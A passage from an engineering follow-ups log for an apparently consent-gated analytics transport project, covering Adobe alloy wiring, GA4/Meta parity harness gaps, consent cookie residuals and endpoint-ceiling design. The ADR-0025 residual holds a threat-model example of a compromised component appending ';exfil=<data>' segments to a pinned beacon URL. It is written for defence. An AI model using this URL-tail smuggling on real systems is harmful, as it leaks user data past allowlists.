  `defaultPersonalizationEnabled:false` interact (`test/wrapped-sdk-host.test.js` AC6 differential); the four-combo e2e
  (`test/eds-boot-alloy.test.js`) drives the REAL delegate and asserts the analytics-only interact actually FIRED
  (distinguishing "sent → seam-stripped" from "suppressed"). **Residual — OQ13-1 (`demdex`/`ad_storage` cookie-write),
  STAYS OPEN:** relaxing `collect` authorizes alloy's full identity/collect on every analytics-yes/pzn-no send. (i) The
  shared identity cookies (`kndctr_`/`AMCV_`/`s_ecid`) + `query.identity.fetch` serve `analytics_storage` —
  consent-consistent, and the seam correctly does NOT strip `query.identity.fetch`. (ii) The genuine residual: a
  `demdex`/`ad_storage` cookie WRITE under denied `ad_storage` is now reachable (before, `collect:"n"` suppressed all
  writes) — pre-existing + orthogonal (`ad_storage` gates neither the old nor new `collect`). **Bound (do NOT
  over-claim):** the endpoint ceiling gates FETCH dispatch, so it holds the demdex.net ad-sync NETWORK EGRESS — but the
  cookie-write-back path (`core/wrapped-sdk-host.js` `cookie-writeback` → `caps.cookies.reconcile`) is UNGATED, so a
  `demdex`/`ad_storage` cookie WRITE landing client-side under denied `ad_storage` is UNCOMPENSATED. Whether that write
  is sync-dependent (then held with the egress) or client-side (a real new write in this posture) is the exact
  creds-gated question OQ13-1 must resolve. Live-Edge confirmation of the stripped-interact shape remains a creds-gated
  residual (013 pattern). Trigger for OQ13-1: cookie-write consent-gating work (the OQ13 item-1 family) OR a creds-gated
  live-Alloy re-probe.
- **alloy-only exposure telemetry.** ✅ GUARDED by spec 034-03 (`composite.accepts("proposition_display")`===false →
  the exposure is cleanly dropped+diagnosed, never thrown; the DISPLAY still works). RESIDUAL (the deeper follow-on, NOT
  built): a **dedicated exposure sink independent of an analytics connector**, so alloy-only personalization can emit
  exposure telemetry without a co-booted `["*"]` connector. Trigger: an adopter runs alloy personalization standalone
  and needs the exposure telemetry.
- **multi-scope personalization / `decisionScopes` request-wiring.** ✅ RESOLVED by spec 034-02 (the text below is
  FALSIFIED — kept struck-through for provenance). The connector now derives `decisionScopes` from the config's
  `placements[].scope` and carries them on the interact (`connectors/alloy/connector.js`), N placements of ARBITRARY
  scopes are accepted (the non-`__view__` rejection was lifted; duplicate scopes are rejected instead), the eager reserve
  reserves one box per scope, and the host maps each returned decision to its box by scope (`wireAlloyDecisions.deliver`).
  RESIDUAL: whether the Edge/Target returns a proposition PER scope is server behavior — rig-stub-proven
  (`rig/alloy-multiscope.mjs` + `test/eds-boot-alloy.test.js` AC5) and additionally the REAL-alloy REQUEST carries both
  scopes (rig-proven, alloy@2.35.0); LIVE per-scope RESPONSE remains a creds-gated residual (013 pattern). ~~This slice
  supports a SINGLE `__view__` placement — alloy's interact requests `__view__` by default (sends no `decisionScopes`),
  so a non-`__view__` scope is REJECTED at validation.~~

**Reviewer-flagged design follow-ons (033-03 gating review — backward-compatible, bounded, NOT fixed this slice):**
- **exposure routing couples to the mutable `window.airlock` global.** ✅ RESOLVED by spec 034-03. `boot()` now
  populates a **deferred composite-emit ref** (`{ accepts, emit }` bound to THE composite this boot assembles) and
  threads it through `bootConnector`→`bootAlloy`; the exposure reporter routes through that ref, NOT the mutable
  `window.airlock`. A mid-session re-boot (`installOnWindow` swapping the singleton) can no longer misroute an
  in-flight exposure to a different composite — proven by the `re-boot no-misroute` test (`test/eds-boot-alloy.test.js`).
  RESIDUALS (034-03 arch review, non-blocking): (a) a mid-session re-boot's in-flight exposure is a SILENT drop (the
  ref stays bound to the now-disposed original composite whose `accepts` still returns true → `emit` lands in a
  terminated-worker ring, non-throwing, no diagnostic) — consider nulling the ref on `dispose` for a consistent
  drop+diagnose; (b) **`composite.accepts(name)` is now a semi-public `window.airlock` method** consumed only
  internally — the **1.0 API pin (spec 037)** must decide whether to document it public or keep it off the installed
  handle (a local predicate). Flagged for 037's surface-freeze. **RESOLVED (spec 037-01, 2026-09-05):** kept OFF the
  installed handle — `accepts` is physically removed from `createComposite`'s returned object (`adapters/eds/index.js`);
  `boot()` rebinds the alloy exposure reporter's `compositeEmit.accepts` to a local predicate over the booted
  connectors instead (byte-for-byte the same `acceptsEvent`-over-`booted` logic `composite.accepts` used, so no
  behavior change), so the frozen `window.airlock` shape is exactly `{ push, pushCritical, setConsent, getState,
  flushNow, stats, dispose }` ([ADR-0017](decisions/adr-0017-airlock-1-0-api-contract.md)). Item (a) above (nulling
  the ref on `dispose` for the silent-drop residual) remains open, unrelated to this closure.
- **`push`/`pushCritical` return the fan-out count to serve the exposure sink's alloy-only detection.** ✅ RESOLVED by
  spec 034-03. `createComposite` now exposes a scoped **`accepts(name)`** predicate; the exposure sink reads
  `accepts("proposition_display")` (unambiguous — distinguishes "no connector accepted" from "no analytics sink"), and
  `push`/`pushCritical` **revert to void** (the 033-03 count-return is gone; the only reader was the exposure sink).
  The write-surface return is no longer overloaded.
- **AC7 vitest fidelity note (not a follow-on, a test-scope disclosure):** the AC7 end-to-end vitest
  (`test/eds-boot-alloy.test.js`) uses a hand-rolled composite fan-out STAND-IN (alloy vocab ignores / GA4 vocab
  captures) rather than the real `createComposite` — because booting a real GA4 chamber alongside alloy under the
  stubbed `Worker` is impractical in the unit harness. The REAL composite gate is covered by the AC4 fan-out-count test
  (`push` returns 1 for `page_view`, 0 for `proposition_display` on an alloy-only composite) + GA4's `["*"]` catch-all
  tests; the full browser geometry/CWV/GA4-capture proof is `rig/alloy-decisions.mjs`.

**Still open / follow-ons (from 033-02, unchanged):**
- **endpoint-ceiling BREADTH grounding (creds-gated live-Alloy).** Since 064-18 `bootAlloy`'s ceiling is the stock Edge and
  demdex endpoint list (`ALLOY_STOCK_ENDPOINTS`, incl. the location-hint path; interact, collect, identity/acquire,
  set-consent). The server-directed ID-sync pixels the Edge *response* returns are element loads, not fetches: the
  chamber tags them (`unbridged-load`, not silent); 064-22 decided they stay tagged, not bridged (live-only, effect is server-side). Trigger: a real-Alloy adopter needs the server-directed syncs, or the alloy real-site residual (an Adobe-stack site — the reference intuit-class site runs no Adobe Web SDK, so the MVP9 rewire never exercises alloy; ADR-0018).
- **`pushCritical` unload fast-path for the wrapped-SDK interact.** alloy's interact is a synchronous vendor round-trip
  (not a sync `sendBeacon`), so `bootAlloy`'s `pushCritical` currently rides the SAME queued `driveEvent` — best-effort
  on unload, no true fast path. A closing `page_view` may not complete before teardown. Trigger: an adopter needs a
  reliable unload-time alloy beacon.
- **config-integrity `disposition:"override"` opt-in (optional).** `bootAlloy` pins `disposition:"hold"` (fail-closed).
  015-02's `"override"` (re-derive a re-pointed interact to the honest host+tenant and SEND, still alerting) could be a
  documented config opt-in for availability-over-integrity. Not built — hold is the safe default.
- **Residual (carried, not retired here):** the hermetic CSP proof (`rig:alloy-csp`, PASS) uses a stub bundle under the
  captured boilerplate CSP; the **live-host Trusted-Types re-confirm + real ~766 KB bundle boot** is deploy/creds-gated
  (ADR-0016 kill-criterion — a restrictive `trusted-types <names>` directive omitting the worker's policy name).

**Original deferral (preserved):** 032 (the config-driven `boot(config)` + its schema) covers the
`createAirlock`-shaped, adapter-booted connectors — GA4, the three pixel vendors, helix-rum. **alloy was not among
them:** it had no `adapters/eds/` boot,
being hosted via `core/wrapped-sdk-host.js` + `connectors/alloy/*` (async stock-SDK load, `createConnectorHost`,
`alloy-chamber.worker.js`, `handle` returns `[]` — a different handle shape than the composite fans to), exercised
only in `rig/`/`test/`. So a `{type:"alloy"}` config entry is alloy's **first-ever adapter boot — spike-sized**,
deliberately out of 032's scope. **Consequence to track:** until this lands, airlock's config/authoring surface
covers GA4 + pixels + RUM but **NOT Adobe/alloy** — half of MVP6's named "GA4 + Adobe/alloy" supported subset
(`docs/releases/mvp6.md`). alloy still runs today via its own host path + rigs; only its *config-driven boot* is
missing.
**Resolution trigger:** before the MVP6 real-production-site validation on an Adobe/alloy stack (the adoption proof
needs alloy instrumentable via the config surface), OR when a real EDS adopter needs alloy in `boot(config)`. Likely
a spike (alloy's adapter-boot path + a composite-compatible handle) then a slice.
**Progress (2026-09-04):** [spec 033](specs/033-alloy-config-wiring/spec.md)'s spike **033-01 returned GO** — the
classic `importScripts` alloy worker + a same-origin stock bundle *do* load under the enforced EDS CSP (the block is
Trusted Types, not `strict-dynamic`; fix = a worker-realm TT policy in airlock's own worker), and the
`driveEvent`→composite reconciliation is feasible. The stock-bundle load is decided by
**[ADR-0016](decisions/adr-0016-alloy-stock-bundle-site-supplied.md)**: adopter-supplied `bundleUrl` (airlock does
not ship it), same-origin byte-pinned recommended, cross-origin (Adobe CDN) supported. The gap CLOSES when **033-02**
lands the build.

## Spec 038 / ADR-0020 (parity harness + parity contract) follow-ups — MVP7

### E10 — purpose-gated credentialed cross-site transport (the "bounded booster") — DEFERRED

**Deferred:** carrying a vendor's cross-site cookie (`fr`/`IDE`) requires a **credentialed egress**
(`fetch(credentials:'include', mode:'no-cors')` from the chamber, per-endpoint allowlisted, `ad_storage`-gated) — the
browser attaches the cookie only where third-party cookies are allowed (Chrome's default as of 2026; blocked on
Safari/Firefox). It is **parity-critical for the Chrome-majority cohort** ([ADR-0020](decisions/adr-0020-parity-contract-anti-drift.md)
commitment 3), but building it is a **security-boundary decision** (it re-attaches the ambient cross-site authority the
seal deliberately strips), and MVP7 only *measures* the gap (038-03), it does not close it. Parked here per the owner's
2026-09-08 call: implement only if a real parity need surfaces. `mode:'no-cors'` yields an opaque response — fine for
fire-and-forget pixels (`/tr`, `/g/collect`, Floodlight), **not** the alloy wrapped-SDK round-trip that reads its
response.

**Resolution trigger:** a real parity need surfaces (a vendor's console shows a material attribution loss attributable
to the missing cross-site cookie, on the allowed cohort) → open the **E10 credentialed-transport ADR** (its own
frame-critique), which also decides the cohort-size question ADR-0020 hands it. The durable cookieless path
(first-party `_fbp`/`fbc`/`gclid` + server-side CAPI) is pursued independently of this trigger.

**Watch-list:** the long-term third-party-cookie trend is **contested, not settled** (Chrome reversed its deprecation
plan in 2024–2025); if Chrome later removes third-party cookies by default, this item's *need* mostly evaporates (the
cookieless first-party + CAPI path becomes the only path) — which is why it is need-triggered, not scheduled.

### ~~`ctx.consent` shape overload across the two GA4 connectors — host-wiring hazard (039-02)~~ — RESOLVED 2026-09-11

~~**Latent, not a live bug** (surfaced by the 039-02 compliance + craft reviews). `connectors/ga4/map.js` (MP path) reads
`ctx.consent` as the **shaped MP object** (`{ad_user_data?, ad_personalization?}`, `"GRANTED"|"DENIED"`), while
`connectors/ga4/gtag.js`'s `encodeGcs` reads `ctx.consent` as the **raw ADR-0007 vector** (`{ad_storage,
analytics_storage, …}`, lowercase `granted|denied`). Same field name, same `connectors/ga4/` dir, opposite shape. No
collision today: the gtag connector is not yet host-wired (each factory gets its own `config.ctx`; tests pass a raw
vector).~~

**Resolution trigger:** the gtag-connector host-wiring slice (the future `manifest`/`init` wrapper, per 039-01's
deviation log — likely grown in 039-03). That slice **must pass the RAW consent vector** to the gtag connector and must
**NOT** reuse the MP shaping path (`adapters/eds/index.js` `ctxWithConsent = shapeMpConsent(...)`): a shaped object
reaching `encodeGcs` resolves every storage purpose to `pending`, so `gcs` is **silently omitted** (no crash, no wrong
value — passes all validity checks, just never emits). Fix at wiring time via a distinct field (e.g. `ctx.consentVector`)
or a shape assertion in `encodeGcs`.

**Resolved 2026-09-11 (`bootGa4Gtag`, spec 041-02):** the gtag connector is now host-wired, and the wiring honored this
exact requirement — `adapters/eds/index.js`'s `bootGa4Gtag` builds `ctxWithConsent = { ...ctxWithSessionState, consent,
consentDefault }` (`adapters/eds/index.js:683`), folding the RAW ADR-0007 vector straight through, and does **not**
reuse `shapeMpConsent` (that shaping stays scoped to the MP path's private `bootGa4Core`, `adapters/eds/index.js:421-422`).
`gtag.js`'s `encodeGcs`/`encodeGcd` resolve `ad_storage`/`analytics_storage` correctly from the live vector — the
silent-omission hazard this item warned against did not materialize.

### `ud[external_id]` same-input efficacy — presence confirmed (038-04), matching NOT confirmed (MVP9 residual)

**Deferred:** [spec 038-04](specs/038-parity-harness/slice-04-advanced-matching-parity.md) confirms Meta advanced-matching
FIELD-**PRESENCE** parity for `ud[external_id]` — airlock attaches a well-formed 64-hex SHA-256 wherever the container's
real capture does (retiring the 026-04 "excused gap" framing; a real `maps` classification via redact-both-sides against
`test/fixtures/meta-tr-pageview.redacted.json`, `test/parity-meta-advanced-matching.test.js`). It does **not** confirm
that airlock hashed the **SAME** `external_id` the container's tag did — the same-input **efficacy** property that
actually makes Meta match the user, which is exactly [ADR-0020](decisions/adr-0020-parity-contract-anti-drift.md)
kill-criterion #1's shape: "present/equal yet value semantics diverge." No redacted-fixture harness can measure this —
both fixtures carry synthetic hash placeholders by construction (R5/ADR-0020) and there is no live "did Meta actually
match" signal available offline. Whether an adopter's airlock deployment sources `external_id` from the identical
first-party identifier the tag-manager container hashed is a **rewire/wiring** decision made when a real site migrates
onto airlock — an **MVP9 real-site rewire/adoption** property, not a parity-harness one. Mirrors ADR-0020's GA4
session-continuity report-note-residual precedent (`adr-0020:135-143`) — a scope residual named in prose, not modeled as
a field bucket.

**Resolution trigger:** the MVP9 real-site rewire spec, when a real adopter's identity wiring for Meta advanced matching
is designed — confirm that airlock's `external_id` source resolves to the identical identifier the container's tag
hashed (or, if a signed-in same-session dual capture becomes available first, fixture-ground it the same way).

### ADR-0020 value-semantics amendment — two kill-criterion #1 residuals now exist (owner signal)

**Signal (not deferred work — an owner decision point surfaced by the 038-04 arch review):** ADR-0020 states that if the
"present/equal yet value-semantics diverge" shape **generalizes**, beacon-field parity becomes "necessary but not
sufficient and this ADR is amended." There are now **two** such residuals: **GA4 session-continuity** (`adr-0020:135-143`)
and **Meta `ud[external_id]` same-input efficacy** (038-04, above). Each slice locally follows the report-note precedent
correctly, but no single diff surfaces the accumulation.

**Owner ruling (2026-09-11): the prose report-note disposition STANDS at two — wait for a third hit (rule of three).**
Two "present/equal yet value-semantics diverge" residuals do **not** cross ADR-0020's amendment threshold; each is
correctly dispositioned as a named prose report-note residual. **No ADR-0020 amendment now**, and no report-modeled
"presence-only"/"value-unconfirmed" field class is built speculatively.

**Resolution trigger:** a **third** independent value-semantics-diverge residual surfaces → re-open the ADR-0020
value-semantics amendment question (a report-modeled presence-only/value-unconfirmed field class vs. keeping the prose
disposition), per the owner's rule of three.

### Parity report does not self-document the presence-only `maps` weakening (038-04 arch nit)

**Deferred:** under redact-both-sides, `ud[external_id]` classifies `maps`, but that means **presence + well-formedness
only**, not value-parity — yet `buildParityReport` (`rig/parity/report.js`) renders it identically to genuine value-parity
fields (`id`/`ev`/`cd[...]`), and `SCOPE_NOTE` caveats only cross-site **transport**, not the hashed-field presence-only
weakening. The durable, machine-consumed report thus self-documents the weaker claim **nowhere** (the caveat lives only in
the descriptor comment + the efficacy entry above). `SCOPE_NOTE` is shared across all vendors, so widening it for a
Meta-only weakening was out of 038-04's blast radius.

**Resolution trigger:** a report consumer needs the presence-vs-value distinction machine-visible (e.g. an MVP9 parity
dashboard), or the ADR-0020 amendment above lands a "presence-only" field class — then thread the caveat through the
report (a per-field note or a `maps`-subtype), not just the descriptor.

### Meta descriptor keys `_fbp`/`fbc` (cookie names) but the real `/tr` wire param is `fbp` (038-04 AC4 residual)

**Deferred (pre-existing 038-01 descriptor-modeling gap, named by 038-04, not fixed there):** `rig/parity/descriptors/meta.js`
lists `_fbp`/`fbc` in `attributionFields` (the COOKIE names) with matching `gapMap` owners, but the real Meta `/tr` beacon
sends the first-party cookie as the query param `fbp` (**no** underscore — see `test/fixtures/meta-tr-pageview.redacted.json`).
So against a REAL capture the descriptor's `_fbp` is skipped as "container never sent it" (`oracle.js:104`) rather than
surfacing as `expected-dropped` — the `_fbp`/`fbc` owned gap is **under-reported** against real captures, and its raw-diff
regression guard is real only against the synthetic fixture (`test/parity-meta.test.js`, which uses `_fbp`). 038-04 took
the AC4 "scope + name" branch (a descriptor comment, `meta.js:61-65`) rather than reconciling the key.

**Resolution trigger:** the chamber cookie-capability follow-up (which makes airlock actually emit `_fbp`/`fbc`) lands, or
a real capture's first-party-cookie parity must be confirmed — then reconcile the descriptor key to the real wire param
(`fbp`) and add a `wireNameMap` / descriptor entry so the gap is surfaced (not skipped) against real captures.

### Shared parity click-id scrub helper is a rule-of-three (extract `scrubUrlIdentifiers`)

**Deferred (surfaced by spec 046-01 reviews, 2026-09-13):** the click-id scrub function `scrubUrlIdentifiers` is now
byte-identical across THREE parity redactors — `rig/parity/redact.js` (Meta), `rig/parity/redact-google-ads.js` (AW), and
`rig/parity/redact-floodlight-ccm.js` (DC, 046-01) — a genuine rule-of-three (docs/conventions.md § Code). The per-vendor
`CLICK_ID_PARAMS` set differs (AW == DC; Meta adds `ttclid`, omits `gclaw`/`gclsrc`), so the extraction is the shared
FUNCTION parameterized by each vendor's param list, not a single shared constant. Deliberately deferred out of 046-01
because it edits two DONE specs' files (the 038 Meta redactor + the 044 AW redactor), which would widen 046-01's
reuse-complete scope.

**Resolution trigger:** a 4th parity redactor is added, or a dedicated parity-redactor cleanup slice is picked up — then
extract a shared `scrubUrlIdentifiers(value, clickIdParams)` (e.g. into a `rig/parity/redact-common.js`) and repoint the
Meta / AW / DC redactors.

## Spec 040-03 (GA4 multi-`en` POST coalesce adapter) follow-ups

### The batch-body marker semantics (`_ee=1` per line; `_et` per-event) are grounded on a SINGLE capture (n=1)

**Deferred:** `connectors/ga4/coalesce.js`'s `coalesceGa4` reproduces the OBSERVED batch **structure** (2026-09-08,
`docs/specs/039-ga4-gtag-connector/slice-04-batched-post-transport.md:28` — `en=page_view&_ee=1\r\nen=<e2>&_ee=1&_et=1`,
gtag's own traffic, demonstrably GA4-accepted) but the sample size is n=1. Two residuals this single observation cannot
close: whether `_ee` is ever CONDITIONAL (the way `_ss`/`_fv` are on a session continuation, `gtag.js:207-209`) rather
than unconditional on every batched line; and whether `_et`'s line-1 absence / exact value matters to GA4 ingest (the
sole capture carried `_et` on line 2 ONLY — airlock instead carries each event's own `_et` per line, a KNOWN, deliberate
divergence from the byte-verbatim capture, see the slice's Assumptions).

**Resolution trigger:** a second independent live batch capture (a different page/property) either confirms or
contradicts the unconditional-`_ee`-per-line / per-event-`_et` model above.

### Deferred live-accept re-validation (GA4 DebugView) of the synthesized batch shape

**Deferred:** `coalesceGa4`'s output is verified against `test/fixtures/parity-ga4-collect-batch.redacted.json`, a
**code-matches-spec-structure** assertion (the fixture is airlock's own synthesized shape, not a raw capture) — it does
NOT close the "does GA4 actually ACCEPT this exact synthesized POST as 2 distinct events" fidelity question. Closing
that requires egressing a fabricated 2-event batch to a live GA4 property and confirming via DebugView that it ingests
as 2 events, not 1 (or 0).

**Resolution trigger:** a GA4 test property WE control becomes available (never Intuit's stage property, per
ADR-0018/ADR-0020) — tracked as a follow-up validation pass, not blocking 040-03's landing.

**Also covered by this same re-check (040-05 payload-ceiling split residuals):** two additional non-parity batch-shape
divergences on the rare split/backstop path — (1) `_ss`/`_fv` session-start flags are repeated on each split POST
(gtag emits them once per session), and (2) a post-split SINGLETON chunk (a split remainder, or an unsplittable
oversized event) is emitted as a single-line POST where gtag would GET a lone event. Same fidelity class; the live-accept
DebugView re-check above closes all of them together.

## Spec 040-04 (dispatch-failure observability) follow-up

### The `setConsent` held-beacon flush still swallows fetch failures

**Deferred:** 040-04 added the `egress-failure` diagnostic at the two `worker.onmessage` dispatch sites (single +
coalesced), but the THIRD dispatch site — `setConsent`'s held-beacon flush (`core/airlock.js` ~`:604`, the held→flushed
path when consent arrives) — still uses the pre-040-04 swallow pattern
(`fetch(...).then(() => { dispatched++; }, () => { dispatched++; })`, no `diagnose`). It is a live-page, observable
dispatch (page alive on consent-grant), so the slice's own AC1 principle ("the swallowed-failure gap is real for all
[dispatch sites]") reads onto it. It was left out of 040-04 on scope grounds — the slice grounded on and covered only the
two `worker.onmessage` sites; the flush never coalesces (per-beacon re-fetch), so it sits outside the coalescing
blast-radius motivation; and the `dispatch(req)` closure is local to `worker.onmessage`, so covering the flush needs
hoisting it to `createAirlock` scope. Compliance + craft both ruled the omission AC1-compliant-as-written but a real
residual to track (mirrors the existing `setConsent` boot-mapper residual).

**Resolution trigger:** hoist the `dispatch(req)` closure to `createAirlock` scope (or add the same diagnostic at the
flush site) so held-beacon flush failures surface identically — a small follow-up whenever failure-observability parity
across all three steady-state dispatch sites is wanted.

## Spec 041-01 (gtag live boot) follow-up — GET-shaped unload-critical dispatcher

### ~~Worker-mapped GET-egress connectors DROP their ring tail at teardown (no GET critical dispatcher)~~ — RESOLVED 2026-09-10 (spec 042)

**Resolved by [spec 042](specs/042-get-critical-unload-dispatcher/spec.md) (both slices, 2026-09-10):** `createCriticalDispatcher` (`core/egress.js`) gained a connector-generic GET `requestMapper` path (`(event) => EgressRequest[]`, dispatched GET/POST-aware via the now-shared `fetchInit`, no per-tracker POST loop, no body budget for GET — A2). `core/airlock.js` wires the connector's own pure `handle` as that `requestMapper` — `createGa4GtagConnector(connectorConfig).handle` for `ga4-gtag` (042-01) and `createPixelConnector(connectorConfig).handle` for `pixel` (042-02) — so a still-buffered ring event (or a `pushCritical`) flushes as a correct GET beacon at teardown (`/g/collect` for gtag, the vendor `/tr` for a pixel) instead of dropping. With both connectors wired, the `workerMappedGetEgress` drop-gate is **retired** (no connector is gated out of the unload path); the invariant it enforced now lives as a `core/airlock.js` comment — a future worker-mapped connector MUST supply a critical mapper (a POST `mapper` like helix-rum's, or a GET `requestMapper`), else its teardown tail mis-maps through the default `mapToMp`. The POST unload path (GA4-MP, helix-rum) stays byte-identical throughout. Byte-parity re-verified against the worker `routeBatch` path (both slices' AC5); gtag carries a documented ctx-frozen-boot-snapshot bound (A1 — a future 017-01 ctx-resend into the worker would need a matching main-thread refresh), while pixel has none (it reads no `ctx`).

## Spec 026-04 (Meta advanced matching) follow-ups

### Mid-session identity invalidation (logout/clear) for pixel advanced matching

**Deferred:** `setIdentity` (`core/airlock.js`) only ADDS/OVERWRITES per-field hashes in the advanced-matching identity cache — a null/absent field on a later `setIdentity` call is simply skipped, never invalidated. So a once-hashed field (e.g. `em`) persists for the rest of the SPA page lifetime: a visitor who logs out or clears their identity WITHOUT a full page navigation still has their previously-hashed `em`/`ph`/… ride the closing/unload beacon within the same page instance — there is no mechanism to clear a cached field mid-session. [ADR-0022](decisions/adr-0022-pixel-advanced-matching-hashing.md) § Consequences names this explicitly as future work ("a mid-session identity change must invalidate/refresh the cache (re-hash + re-post); the common session-stable case is a no-op") — only the overwrite-refresh half is built (a later `setIdentity({ em: newValue })` correctly replaces the cached hash); explicit invalidation (clearing a field on logout) is not.

**Resolution trigger:** when a real SPA logout-without-navigation flow needs the pixel's advanced-matching identity cache cleared mid-session (rather than relying on a full page reload/re-boot to reset the in-memory cache). See [ADR-0022](decisions/adr-0022-pixel-advanced-matching-hashing.md) + spec [026-04](specs/026-generic-pixel-connector/slice-04-advanced-matching.md).

### Signed-in `ud[em]`/`ph` live capture to ground the hashed-PII advanced-matching fields

**Deferred:** 026-04 shipped the *capability* to emit `ud[em]`/`ud[ph]` (Meta-doc-grounded normalization + SHA-256 hashing, [ADR-0022](decisions/adr-0022-pixel-advanced-matching-hashing.md) A4) — but end-to-end parity **confirmation** ([spec 038-04](specs/038-parity-harness/slice-04-advanced-matching-parity.md)) needs a real, signed-in beacon capture that actually carries them. That capture is currently un-obtainable in-repo: the intuit-class parity reference page (`stage.erp.intuit.com`) is an anonymous visit carrying no PII, and captures are local-only (R5 / ADR-0020) — so no committed fixture can carry `ud[em]`/`ud[ph]`. Until then, these two fields stay Meta-doc-grounded-by-analogy (not capture-witnessed) and are re-owned as an excused `gapMap` entry in the parity harness rather than confirmed `maps`.

**Resolution trigger:** a real signed-in (redacted) capture becomes available — carrying `ud[em]`/`ud[ph]` — so the 038-04 parity oracle can confirm them the same way it confirms `ud[external_id]` today.

**Landed 2026-09-11 ([spec 038-04](specs/038-parity-harness/slice-04-advanced-matching-parity.md) AC3):** the re-own described above is now built — `rig/parity/descriptors/meta.js`'s `gapMap["ud[em]"]`/`["ud[ph]"]` owner changed from `"026-04"` (capability shipped) to `"signed-in ud[em]/ph live-capture follow-up"` (this entry), staying `expected-dropped` (green), never `maps`. `ud[external_id]` — the sibling field this same slice DID confirm `maps` (via redact-both-sides against the real capture, `test/parity-meta-advanced-matching.test.js`) — is the worked precedent this entry's resolution trigger points at. The capture-availability trigger above is unchanged and still open.

### Pixel advanced-matching observability: identity cache/miss state is invisible to the 028 inspector

**Deferred:** the advanced-matching identity cache (`core/airlock.js`'s `identityCache`) and its cold-miss path (a `ud[...]` field omitted from a beacon because the eager hash hadn't resolved yet at read time) emit no [028 inspector](specs/028-enforcement-inspector/spec.md) diagnostic — a cold-miss omission is currently undiagnosable from outside the code, only inferable by comparing a beacon against the expected field set. [ADR-0022](decisions/adr-0022-pixel-advanced-matching-hashing.md) § Open questions names this explicitly ("should the orchestrator also expose the cache/miss state to the inspector (028) so a cold-miss omission is diagnosable rather than silent? Deferred to 026-04") — not built there either.

**Resolution trigger:** a diagnosable cold-miss is needed on a real property (a field silently missing from a live beacon with no way to tell why from the inspector).

### Pixel identity-error diagnostic

**Deferred:** the pixel chamber's WebCrypto-unavailable throw (no `crypto.subtle` in a no-WebCrypto realm) is swallowed by a bare `.catch(() => {})` in the worker, so hashing would silently no-op rather than surface anywhere — no value-free `{type:"identity-error", field}` signal is emitted ([026-04 slice doc](specs/026-generic-pixel-connector/slice-04-advanced-matching.md), craft review). Near-unreachable today (an HTTPS worker or Node 18+ both expose `crypto.subtle`), and the chamber has no log channel by design (ADR-0001) — building a new protocol surface for a currently-unreachable path was deliberately skipped.

**Resolution trigger:** a real WebCrypto-absent environment surfaces (a runtime/embed where `crypto.subtle` is genuinely unavailable to the pixel chamber).

## Spec 045-03 / ADR-0024 (fan-out re-map) follow-up

### Capture the additive-optional contract carve-out authoritatively

**Deferred (surfaced by the 045-03 arch review, 2026-09-13):** [ADR-0017](decisions/adr-0017-airlock-1-0-api-contract.md)'s
frozen-core rule reads "a superseding ADR + a major-version break," but the project routinely evolves the frozen
`EgressRequest` contract with **additive-optional** fields (`event` — ADR-0023; `remapKey` — ADR-0024) as semver-minor,
non-breaking changes, each governed case-by-case by the adding ADR. That carve-out is established by precedent, not written
into ADR-0017 or `docs/conventions.md`.

**Resolution trigger:** the next additive-optional contract field, or an ADR-0017 revisit — then either amend ADR-0017 with
the additive-optional carve-out or record it in `docs/conventions.md` § Code, so a future contributor need not infer it from
precedent.

## Spec 046 (Floodlight/DC) follow-ups

### DC activity gap-owned fields (custom vars, wire-fidelity, enhanced-match) — MVP9

**Deferred (surfaced by 046-02, 2026-09-13):** the DC `activity` beacon's parity descriptor
(`rig/parity/descriptors/floodlight-activity.js`) gap-owns fields airlock has no honest source for yet: `u10`/`u12`/`u99`
(container data-layer **custom variables** — "DC custom-variable mapping follow-up (MVP9)"), `em`/`user_data_mode`/`epver`
(**enhanced-match conversion activity** — MVP9, spec §A5), and `dc_fmt` ("DC activity wire-fidelity follow-up"). They are
`expected-dropped` (green, each with a named owner), never `maps` — airlock emits only the 7 honestly-derivable fields
(`src`/`type`/`cat`/`npa`/`gcs`/`gcd`/`auiddc`).

**Resolution trigger:** the DC custom-variable mapping surface (a container data-layer → activity `u<n>` mapping) or the
MVP9 enhanced-match conversion-activity work lands — then re-own the relevant fields from `expected-dropped` to `maps`.

### ADR-0025 endpoint-ceiling residuals (matrix-tail append + anchor granularity)

**Deferred (surfaced by the 046-02 arch review, 2026-09-13):**
[ADR-0025](decisions/adr-0025-endpoint-ceiling-matrix-prefix-match.md)'s segment-anchored prefix pins origin +
`/activity;src=<id>` but NOT `type`/`cat`, and admits any trailing `;`-segments after the anchor — the matrix-path
analogue of ADR-0006 residual (i) (a compromised chamber could append `;type=<evil>;exfil=<data>` to the pinned
host+path; no new-destination escape, since origin+path+`src` stay pinned).

**Resolution trigger:** the matrix-tail append surface is deemed to warrant tightening — pin `type`/`cat` in the declared
prefix, or apply payload-governance ([ADR-0012](decisions/adr-0012-payload-governance.md)) to the matrix tail.

### Seal-hold connectors: single `{ connector, remap }` factory for the deferred real boot

**Deferred (surfaced by the 046-03 arch review, 2026-09-13; applies to AW 044-02 too):** a `holdOnDenied` connector today
exposes TWO separate factories that each take overlapping config — `createGoogleAdsConnector` + `createGoogleAdsRemap`
(044-02), and now `createFloodlightConnector` + `createFloodlightRemap` (046-03, config = `conversionId`/`src`/`type`/`cat`/
`endpoint`/`activityEndpoint`). The re-map path is proven in tests; the real `adapters/eds` boot is deferred. When that
boot lands it MUST feed both factories from ONE config — otherwise a grant-flush would re-map under a different identity
(e.g. a different `src`) than the held beacon declared, and the endpoint-ceiling would then correctly HOLD the flush. For
the fan-out (Floodlight) this lockstep spans more fields than AW's 1:1 case, widening the drift surface.

**Resolution trigger:** the `adapters/eds` boot wiring for a seal-hold connector lands (AW or Floodlight) — then converge
on a single factory returning `{ connector, remap }` (or a shared config object both consume) so the connector's declared
identity/endpoints and its re-map are guaranteed to agree. Applies equally to 044-02 — belongs in the boot follow-up, not
a connector slice.

## Spec 047 (OneTrust consent-input driver) follow-ups

### Observability: a resolved-surface-maps-to-nothing signal (dead map vs legitimate pending)

**Deferred (surfaced by the 047-01 arch review, 2026-09-13):** `mapOnetrustConsent` (`drivers/consent/onetrust.js`)
collapses "OneTrust not yet resolved" and "the host map covers no in-scope purpose" to the same empty `{}` vector. A host
that misconfigures `groupPurposeMap` (e.g. an empty map) silently HOLDS every ad/analytics beacon forever — the safe
direction, but with no diagnostic to distinguish a dead map from a legitimate pending.

**Resolution trigger:** the 028 inspector / a debug channel gains consent-input observability — emit a debug signal when a
*resolved* OneTrust surface maps to an empty vector.

### Integration-test the live-`window` adapter glue line

